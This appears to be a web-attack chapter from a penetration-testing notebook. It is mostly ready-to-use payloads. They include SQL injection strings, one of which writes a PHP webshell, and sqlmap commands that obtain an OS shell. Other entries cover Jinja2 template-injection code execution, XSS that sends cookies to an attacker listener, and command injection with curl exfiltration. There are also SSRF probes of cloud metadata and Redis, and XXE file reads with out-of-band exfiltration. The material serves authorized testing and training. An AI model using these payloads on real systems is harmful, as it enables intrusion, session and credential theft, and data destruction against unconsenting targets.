# 07 · Web Attacks

> Phase goal: Identify and exploit web vulnerabilities to gain access or escalate privileges.
> Manual testing first — understand the vulnerability before reaching for automation.

---

## Methodology

```
1. Map all endpoints — dirs, vhosts, params
2. Identify technology stack — language, framework, server
3. Test each parameter manually for injection
4. Identify vulnerability class
5. Exploit manually → then automate if needed
6. Document the why — why does this input reach the interpreter?
```

---

## SQL Injection

### Manual detection

```
# In URL parameter or form field — try these one at a time
'
''
`
')
"))
' OR '1'='1
' OR 1=1--
' OR 1=1#
admin'--
```

### Manual exploitation — MySQL

```sql
-- Enumerate columns
' ORDER BY 1--
' ORDER BY 2--   (increment until error → you know column count)

-- UNION SELECT
' UNION SELECT NULL,NULL,NULL--
' UNION SELECT 1,2,3--

-- Get database info
' UNION SELECT 1,database(),3--
' UNION SELECT 1,user(),3--
' UNION SELECT 1,version(),3--

-- List tables
' UNION SELECT 1,table_name,3 FROM information_schema.tables WHERE table_schema=database()--

-- List columns
' UNION SELECT 1,column_name,3 FROM information_schema.columns WHERE table_name='users'--

-- Dump data
' UNION SELECT 1,username,password FROM users--

-- Write webshell (if FILE privilege)
' UNION SELECT 1,"<?php system($_GET['cmd']); ?>",3 INTO OUTFILE '/var/www/html/shell.php'--
```

### SQLMap

```bash
# Basic scan
sqlmap -u "http://$DOMAIN/page.php?id=1" --batch

# POST request
sqlmap -u "http://$DOMAIN/login.php" --data "user=admin&pass=test" --batch

# From Burp request file
sqlmap -r request.txt --batch

# Enumerate
sqlmap -u "http://$DOMAIN/page.php?id=1" --dbs --batch
sqlmap -u "http://$DOMAIN/page.php?id=1" -D <db> --tables --batch
sqlmap -u "http://$DOMAIN/page.php?id=1" -D <db> -T <table> --dump --batch

# Get shell
sqlmap -u "http://$DOMAIN/page.php?id=1" --os-shell --batch
```

---

## IDOR (Insecure Direct Object Reference)

```
1. Diff two authenticated sessions' requests for any opaque ID (user_id, order_id, UUID)
2. Try incrementing/decrementing numeric IDs; swap one user's ID/token into another's request
3. Check write paths (POST/PUT/DELETE), not just reads — write IDORs get missed more often
4. Check IDs hidden in API responses (JSON fields) even if not shown in the UI
```

---

## Server-Side Template Injection (SSTI)

Test each engine's own math syntax one at a time rather than a single combined polyglot — a polyglot mixing multiple bracket styles can confuse markdown/template renderers in whatever tool you're viewing this in, same as it's meant to confuse the target's template engine.

| Engine | Test payload | Expected result |
| --- | --- | --- |
| Jinja2 / Twig | `{{7*7}}` | `49` |
| Freemarker / Velocity | `${7*7}` | `49` |
| Pebble | `#{7*7}` | `49` |
| Smarty | `{7*7}` | `49` |
| ERB (Ruby) | `<%= 7*7 %>` | `49` |

Escalate to RCE once the engine is confirmed (Jinja2 example — written across two lines so no renderer mistakes it for live template syntax):

```jinja2
{{ self.__init__.__globals__.__builtins__
   .__import__('os').popen('id').read() }}
```

---

## Cross-Site Scripting (XSS)

### Detection

```javascript
// Basic reflection test
<script>alert(1)</script>
"><script>alert(1)</script>
'><script>alert(1)</script>
<img src=x onerror=alert(1)>
<svg onload=alert(1)>
```

### Cookie stealing (stored/reflected)

```javascript
// Payload — send to your server
<script>fetch('http://$HOST:8080/?c='+document.cookie)</script>
<script>new Image().src='http://$HOST:8080/?c='+document.cookie</script>

// Listener on attacker
python3 -m http.server 8080
```

---

## File Upload Bypass

```
1. Raw malicious extension first (.php, .phtml, .jsp) — don't assume filtering exists
2. Swap Content-Type to image/jpeg while uploading .php
3. Double extension: shell.php.jpg
4. Alternate extensions the server still executes: .phtml, .php5, .pht
5. Prepend magic bytes (\xFF\xD8\xFF) to the shell to pass content-sniffing
6. .htaccess trick: AddType application/x-httpd-php .jpg in a writable upload dir
7. Confirm the upload path is directly browsable/executable before assuming RCE
```

---

## Command Injection

```bash
# Basic test payloads
; id
| id
&& id
|| id
`id`
$(id)

# Blind detection — time-based
; sleep 5
| sleep 5

# Exfiltrate output — blind
; curl http://$HOST:8080/?o=$(id|base64)

# Bypass filters — space
{id}
$IFS   # internal field separator
%09    # tab
{IFS}

# Bypass filters — characters
c'a't /etc/passwd
c"a"t /etc/passwd
```

---

## SSRF (Server-Side Request Forgery)

```bash
# Basic test — point to your server
http://$HOST:8080/test

# Internal network probe
http://127.0.0.1/
http://localhost/
http://169.254.169.254/   # AWS metadata

# Port scan via SSRF
http://127.0.0.1:22
http://127.0.0.1:3306
http://127.0.0.1:6379   # Redis

# Protocol smuggling
file:///etc/passwd
dict://127.0.0.1:6379/info
gopher://127.0.0.1:6379/_%2A1%0D%0A%248%0D%0Aflushall%0D%0A   # URL-encoded Redis command via gopher
```

---

## XML External Entity (XXE)

```xml
<!-- Basic file read -->
<?xml version="1.0"?>
<!DOCTYPE root [
  <!ENTITY xxe SYSTEM "file:///etc/passwd">
]>
<root>&xxe;</root>

<!-- Blind XXE — exfiltrate via OOB -->
<?xml version="1.0"?>
<!DOCTYPE root [
  <!ENTITY % xxe SYSTEM "http://$HOST:8080/evil.dtd">
  %xxe;
]>
<root/>

<!-- evil.dtd on attacker -->
<!ENTITY % file SYSTEM "file:///etc/passwd">
<!ENTITY % eval "<!ENTITY &#x25; exfil SYSTEM 'http://$HOST:8080/?x=%file;'>">
%eval;
%exfil;
```

---

## Using Web Proxies — Burp Workflow

```
1. Set browser proxy → 127.0.0.1:8080
2. Intercept request in Proxy → HTTP history
3. Right click → Send to Repeater (Ctrl+R)
4. Modify request → Send → analyse response
5. For brute force → Send to Intruder (Ctrl+I)
   → Positions → mark payload points
   → Payloads → add wordlist
   → Start attack
6. For parameter discovery → Extensions → Param Miner
```

### Common Burp tips

```bash
# Match and replace — add header to every request
Proxy → Options → Match and Replace → Add
Type: Request header
Match: (blank)
Replace: X-Forwarded-For: 127.0.0.1

# Decode/encode
Decoder tab → paste value → decode as URL / Base64 / HTML

# Compare responses
Send two requests to Comparer tab
```

---

## Web Checklist

- [ ] All directories and files enumerated
- [ ] All vhosts discovered
- [ ] All parameters tested for injection
- [ ] SQLi tested — manual first, SQLMap second
- [ ] IDOR tested on every ID-bearing endpoint, read and write
- [ ] SSTI tested where user input reaches a template
- [ ] XSS tested on all input fields
- [ ] File upload tested — extension and content-type bypass
- [ ] SSRF tested on URL parameters
- [ ] LFI/RFI tested on file parameters
- [ ] XXE tested on XML inputs
- [ ] Command injection tested on OS-interacting inputs

---

*[← Back to Index](./README.md)*
